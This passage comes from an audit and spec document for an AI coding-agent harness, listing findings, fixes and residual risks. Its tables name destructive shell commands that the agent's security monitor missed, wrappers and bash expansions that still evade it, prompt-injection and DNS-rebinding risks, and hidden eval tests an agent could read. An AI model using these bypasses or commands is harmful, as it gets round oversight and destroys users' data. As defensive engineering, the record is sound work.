| G5 | Trigger of Q46 | ≥ 5 real cases of information that only existed in ai-memory. **Q62:** 0 in 28 runs; Q46 closed until the first case **2026-10-07:** Q46 implemented by the operator's decision (A84) |
| G2 | Trigger for MCP client / LSP | First real task that requires a third-party tool, or a navigation error that `grep`+`tsc` do not solve **2026-10-07:** LSP built by the operator's decision (SPEC-0017, ADR-0029, A85) |

## 12. Results of the audit of waves 1–5

Skeptical audit of 2026-10-03 on `main` @ `64eb5b5` (`pesquisas/reports/Auditoria SPEC-0013
ondas 1-5.md`, outside this repository). Green did not prove correctness: the findings below passed
all the tests. Each correction track proved the red (the test fails without the fix)
before the green and was merged into `main` with `--no-ff`.

### 12.1 Findings and where they were fixed

| Track | Sev. | Item | Finding | Fix (commit · merge) |
|---|---|---|---|---|
| R1 | HIGH | Q25 | `hx run --revert` restored every path different from the snapshot: it reverted the user's edits and deleted uncommitted new files | `sealSnapshot` records the final state at the end of the run; the revert only touches paths the run changed and that remain as the run left them; the rest becomes a conflict; without a seal, it refuses; `--dry-run` (`9792fee` · `691b93e`) |
| R2 | HIGH | Q30 | `spawn_team`'s worktree isolation not wired in production; unsupported `isolation:"worktree"` ran in the root without error; a child that committed lost its work; the child started from HEAD | Wired in the `Orchestrator` (local backend), explicit refusal without support, patch against the base commit, worktree from the parent's working tree, the child's tools in a `Sandbox` rooted in the worktree (`87289c4` · `59aaf08`) |
| R3 | HIGH | Q24 | `hx resume` broke in CORRECT (`report?.feedback is not a function`); `halted_user`/`time_limit`/`halted_no_progress` refused as "já concluído" | `loadResumeState` rebuilds the report; these outcomes (and `halted_llm_error`, `failed_exception`, `halted_budget`) go back to the last phase; e2e tests with a real `Orchestrator` and the CLI (`83f0384` · `6ae3b9e`) |
| R4 | MEDIUM | Q21, Q22, Q23 | `condenseOutput` could return more than the input (`slice(-0)`); the handoff/reviewer diff ignored new files and repos without a commit; a git failure became a silent empty diff | Hard ceiling (failures ≤ half the budget); `git add -N` in a temporary index; empty tree without HEAD; warning "diff indisponível" and `review_diff_unavailable`; `.ai/runs/**` and `.hx/runs/**` out of the diff (`f7d66ca` · `677f93d`) |
| R5 | MEDIUM | Q32 | `security_monitor` blocked `bun test 2>&1 \| tail -50` and let through `rm --recursive --force`, `rm -R`, `find -delete`; `protected_paths` matched the raw text (`./docs/../config.toml`, absolute, `.git/hooks/`, `sub/.env`) | Same parser as `shell.ts`; destructive commands recognized behind `sudo`/`env`/`xargs`; paths resolved from the root, following symlinks, outside the root denied (`f8025a2` · `35d99ef`) |
| R6 | LOW | Q35, Q37 | `history-<n>.jsonl` recorded the full transcript without `HX_LOG_PAYLOADS` (tension with D4); above 32 KiB the cut removed the most specific AGENTS.md | Only metadata by default (redacted content only with `HX_LOG_PAYLOADS=1`); `fitSpecificFirst` keeps the most specific one and cuts the general ones (`b1185bc` · `7a9bdb5`) |
| R7 | leftovers | Q24, Q25, Q30, Q32, Q37 | Resume's `runId` not validated (`../../fora`); `bash -c "rm -rf x"` and `sudo -u root rm -rf` passed; the child's `run_command` wrote into the parent's `node_modules`; an AGENTS.md symlink to the outside went into the prompt; `--revert` without `runId` validation | `assertRunId` in resume and revert; wrappers and `sh -c` examined recursively; the child's `node_modules` is a copy (`cp -a --reflink=auto`) and the worktrees go to `<git-common-dir>/hx-worktrees`; a symlink outside the root becomes `instructions_skipped`; documentary test of the `docs/adr/**` glob (`f77ab06`, `eae7b2b` · `7896c4d`) |


After R7, the real validation (§8.1) and the residual risks of §12.2 became more tracks, with
the same rule (red proven before green):

| Track | Origin | Finding | Fix (commit · merge) |
|---|---|---|---|
| eval | real validation | In the jail, the eval room received `node_modules` through a symlink to outside the root, which the jail does not mount: the agent was left without dependencies | Room on disk (`HX_EVAL_DIR`, default `~/.cache/hx/eval`) and `node_modules` copied with reflink (`a54f582` · `df34c2d`) |
| R8 | real validation | A run killed in the first phase had no `state.json` (not resumable); headless `hx run` without SIGINT/SIGTERM handling (no report, no seal) | `state.json` written at the start of the workflow; `Orchestrator.interrupt` → `halted_user`, report, seal, exit 130/143; a 2nd signal forces (`c94a8d9` · `8627d94`) |
| S1 | R8 | The 1st signal waited for the LLM call in progress; `claude_agent`/`claude_api` runners without abort; `--agentic` exited `interrupted` | `AbortSignal` down to the LLM `fetch`; abort kills the runners' process group; `--agentic` exits `halted_user`; signal handlers removed at the end (`3b9fcf8` · `a630f23`) |
| S2 | R5/R7 | `su -c` and an unknown wrapper option fooled `security_monitor`; the `workers.toml` in `.ai/` unprotected; `tsc` did not type `.ai/hooks/` | `su -c` examined; an unknown option makes the hook conservative; `timeout`/`nice`/`nohup`/`stdbuf`/`ionice`; `.ai/*.toml` protected; `.ai/hooks` in the `tsconfig` (`cbbee5f` · `4897bec`) |
| S3 | R1/R2/R7 | The snapshot recorded non-ignored secrets; child without `node_modules` on macOS | Secrets (`isSecretPath`) out of the shadow git and untouched by the revert; per-platform copy (`cp -cR` on macOS, `cpSync` as a fallback) with a slow-copy warning (`9d0d7e4` · `1868462`) |
| S4 | R3 | Resume did not check root/HEAD; `phases` duplicated the interrupted phase | Root and HEAD in `state.json`; another root refused; advanced HEAD refused unless `--force` (`resume_head_mismatch`); the run's own commit does not count; no duplicate (`2593e29` · `e7d8efe`) |
| S5 | R4/R6 | `feedback()` without the gate's command; the AGENTS.md block exceeded 32 KiB with the note; compaction summarized `skill_open`; writes through `run_command` out of the touched files | Command in the feedback; block ≤ 32 KiB; opened skill re-injected; `run_command` records what changed in `git status` (`fbef312` · `2c3662a`) |
| S6 | R4 | Hunting the flaky test: `--rerun-each` broke the `TMPDIR` preload (ENOENT from the 2nd pass on) | The preload keeps the base with `--rerun-each` (`58da592` · `c5bd8bf`) |
| eval | §8.1 | The eval JSONL only kept the oracle's exit (case 08 failed 3/3 without knowing why); the suite's tests copied `node_modules` for each room (CPU spikes) | `oracleFailures` in the attempt and printed by `hx eval`; the suite's tests link `node_modules` (`718b8eb` · `26e5645`) |

Q02, Q35.1–3, Q37.1 and Q43 came out **OK** in the audit (low caveats); Q36 is not verifiable
by design (G1).

### 12.2 Residual risks (recorded by the tracks, without a fix)

Updated after R8 and S1–S6; what those tracks closed left the table.

| Origin | Risk |
|---|---|
| R1 | A user edit **during** the run enters the final state and is reverted with the run; runs before the seal are not reversible; a revert without `--dry-run` applies directly |
| R2/R7/S3 | Worktree isolation only on the local backend (ssh/container/jail refuse with an error); orphan worktree after SIGKILL until `git worktree prune`; on ext4 the `node_modules` copy is a real copy on disk; the macOS path was only tested through the argv |
| R3 | The resumed phase starts from scratch (conversation lost, cost paid again, no effect dedupe); Q24.4/Q24.5 without a strong test |
| R4 | `--path-format=absolute` requires git ≥ 2.31 |
| S2 | Wrappers outside the list (`setsid`, `taskset`, `unshare`, `ssh host cmd`, `python -c`, `busybox sh`) still pass; an unknown option produces a false positive (`sudo --nova grep -r kill src` blocked); path comparison is case-sensitive; an ADR created by `hx wiki new adr` cannot be edited by `edit_file` |
| S3 | The secrets filter also leaves `credentials`, `*.p12`, `.gnupg/` out of the snapshot, and the revert does not undo them; the slow-copy warning fires with the machine under load even with reflink |
| S5 | `run_command` does not detect a re-edit of a file that was already dirty (the porcelain does not change) |
| Tests | A flaky failure under load, not reproduced in isolation: case 07's `vite build` killed by SIGKILL in `test/eval/cases.test.ts` (three `it.concurrent` oracles); no OOM in the kernel log |
| Jail | Domain network only covers SOCKS clients (e.g. `curl` via `ALL_PROXY`) through a unix socket: ai-jail denies TCP on loopback, so `bun install`/`npm`/`pip`/`git` over the network inside the jail are not supported; opaque TLS tunnel (no SNI inspection) |
| Q50 | **DNS rebinding:** `web_fetch` checks the addresses and then `fetch` resolves the name again; a hostile DNS can swap the public IP for an internal one between the two resolutions (the manual redirect re-checks each hop, not the connection). Closing it requires connecting to the checked IP with the name's SNI/`Host` |
| Q50 | **Content injection:** the fetched text enters the researcher's context; the defense is in the prompt (`<untrusted_web_content>`, profile and skill) and in scope (the researcher only reads, without `run_command` or writes), not in code. An injected instruction can still bias the report the parent receives |
| Q50 | **Leak through a query:** the internet is open; whatever goes in the URL or the query leaves the machine. Mitigated by the prompt (no code/secret in a query), by redaction in the event and by `hx doctor`, which shows who has network; there is no outbound content filter |
| Q50 | DuckDuckGo may rate-limit or change the HTML: `web_search` returns `ERROR` (no result), without an automatic alternative |
| Q51 | **Legitimate silent run:** a single step without an event for more than `max_idle_seconds` — `claude -p` (the runner only emits start and end), a long worker or a gate (`runGates` does not emit per gate until it finishes) — is stopped as idle. Mitigation: the limit is 1 h and configurable (0 turns it off) |
| Q51 | Gate and preflight do not receive the abort signal: the watchdog fires, but the run only closes when the step in progress returns |
| Q52 | **Agentic run without a commit:** a manager that ends without any `commit` attempt keeps its own outcome (`completed` if it ended well); the outcome only reads what happened, not what was left untried |
| Q52 | **Coverage by agent name:** a failed delegation is considered covered by any later successful delegation to the same agent, even for another part of the task; `report.json` does not know whether the scope was the same |
| Q52 | The interactive session (`openSession`) keeps the children on the normal `[budget]`; only `hx run --agentic` switches to `[budget_agentic]` |
| Q53 | The filter does not model `$'…'` nor brace expansion `{a,b}`: the text passes as an argument and bash expands it; the allowlist still checks each part's program, so this does not open a new program, but the real argv may differ from what the filter saw |
| Q56 | The detached run has no owner: if nobody calls `hx_status`, a stuck run only stops at the inactivity limit (Q51) or at the total (3 h); `hx_runs` shows `stopped` when the process died without `run_end` |
| Q56 | `hx_interrupt` only reaches runs on this machine (local pid); a run launched on another machine is not interrupted by MCP |
| Q57 | **Salvage with someone else's dirt:** the diff from before IMPLEMENT is the base; an outside process that changes the working tree during the phase counts as the agent's work and goes to the gates (which decide) |
| Q57 | The list of new files is the untracked ones at the end of the phase: an untracked file that already existed before the run appears as new to the reviewer and may produce `stray_file_suspect` |
| Q57 | `stray_file_suspect` is by name: a scratch file with an ordinary name (an a2.test.ts) passes without warning; the real filter is the reviewer |
| Q58 | Detection is by the provider's error text; if it changes the message, the 400 becomes fatal again (and the test does not notice). A model marked as without streaming stays that way until the process ends |
| Q59 | Small suite at the ceiling: 3 cases, k=1, 3/3 in the first baseline; it may not separate a regression from noise. More cases or k=3 before using the comparator as a gate |
| Q59 | The real reviewer was the fallback: with `gpt-5.6-terra` at 429, the M2 measurement holds for `claude-sonnet-5`. On every call hx requests the primary model again (A46's 15-min cooldown covered catalog 400s, not 429; resolved by Q60) |
| Q59 | The reviewer's `max_iterations = 12` is not enough for the F3d-3 change (`completed_unreviewed`); no false approval occurred, but an inconclusive review proves nothing either |
| Q59 | `reference/` and the hidden tests live in `evals/`, outside the room; with `backend = "local"` (without the jail) the agent could read them by absolute path |
| Q59 | The other `Bun.spawn` calls in `src/` without an explicit `env` also do not see mutations of `process.env`; only `hxAgent`'s depended on it (A70) |
| Q60 | Detection by the error text: if the provider changes the message, the exhausted quota goes back to being requested on every call (without breaking anything, just slower). An account re-authenticated in the proxy is only used again when the 15 min expire |
| Q61 | The reviewer's final turn decides without being able to open a file: it may fail something for not having seen it (the prompt says to fail only what contradicts). The F4/F5c/F6 oracles accept readings the task leaves open (format of `dia`, order, level of each alert); a solution that makes those choices differently passes |
| Q62 | Q29's measurement is approximate: the events keep 300 characters of the result and the size comes from the growth of the prompt (floor 3.1%, ceiling 72% if each multi-tool turn counts in full) |
